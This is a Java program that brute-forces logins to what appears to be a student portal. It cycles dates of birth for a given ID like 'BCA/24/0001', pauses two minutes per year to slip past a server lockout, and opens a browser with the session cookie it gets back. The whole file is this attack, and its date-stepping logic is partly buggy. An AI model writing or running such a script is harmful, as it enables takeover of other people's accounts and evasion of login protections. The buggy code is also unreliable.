package justtest;

import java.util.Scanner;

public class App {
    public static void main(String[] args) throws InterruptedException {
        System.out.println("\n\n\nenter your id\n exp BCA/24/0001\n");
        Scanner sc = new Scanner(System.in);
        String username = sc.next();
        sc.close();


        String dateofbirth = "01/08/2006";
        int date = 01;
        int month = 8;
        int year = 2006;

        checker checking = new checker();
        String cookie = null;
        while(true) {
            
            cookie = checking.check(username, dateofbirth);
            if(cookie == null){

                if(date <=30){
                    date++;
                    dateofbirth = String.format("%02d", date)+"/"+String.format("%02d", month)+"/"+year;

                } else if (month <12) {
                    month++;
                    dateofbirth = String.format("%02d", date)+"/"+String.format("%02d", month)+"/"+year;
                    date = 0;
                }
                else  {
                    if(year < 2010){
                        System.out.println("\n\nstop for 2 minutes for server reset");
                        Thread.sleep(120000);
                        year++;
                        dateofbirth = String.format("%02d", date)+"/"+String.format("%02d", month)+"/"+year;
                        date = 0;
                        month = 1;
                    }
                    else {
                        System.out.println(username+" did not work");
                        break;
                    }
                }

                    
            }
            else{
                System.out.println("Opening browser...");

                OpenWithCookie ob = new OpenWithCookie();
                ob.redirect(cookie);

                break;
            }
        }
    }
}
